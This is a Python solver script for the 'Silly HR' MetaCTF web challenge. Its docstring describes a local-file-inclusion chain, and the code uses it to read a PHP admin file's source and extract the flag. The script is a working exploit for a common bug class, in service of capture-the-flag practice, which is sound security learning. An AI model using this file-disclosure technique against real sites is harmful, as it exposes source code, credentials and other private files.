#!/usr/bin/env python3
"""Silly HR (MetaCTF Web) — LFI source disclosure.

Chain
-----
1. index.php does `include "app/".$_GET["m"]` (path traversal → LFI).
2. `app/resume.php` does `@readfile('./'.$_GET["f"])`, so it echoes the *raw*
   bytes of any file (including PHP source, without executing it).
3. `app/admin.php` hardcodes the flag as the admin passcode:
       $flag = 'MetaCTF{...}';
       if ($_GET["pwd"] == $flag) { echo $flag; }
"""
import argparse
import re

import requests


def solve(target):
    base = target.rstrip("/")
    r = requests.get(base + "/", params={"m": "resume.php", "f": "app/admin.php"},
                     timeout=20)
    m = re.search(r"MetaCTF\{[^}]+\}|flag\{[^}]+\}", r.text)
    if not m:
        raise SystemExit("[-] flag not found in app/admin.php source")
    flag = m.group(0)
    print(f"[+] FLAG: {flag}")
    return flag


if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("--target", default="http://host1.metaproblems.com:4725")
    args = p.parse_args()
    solve(args.target)
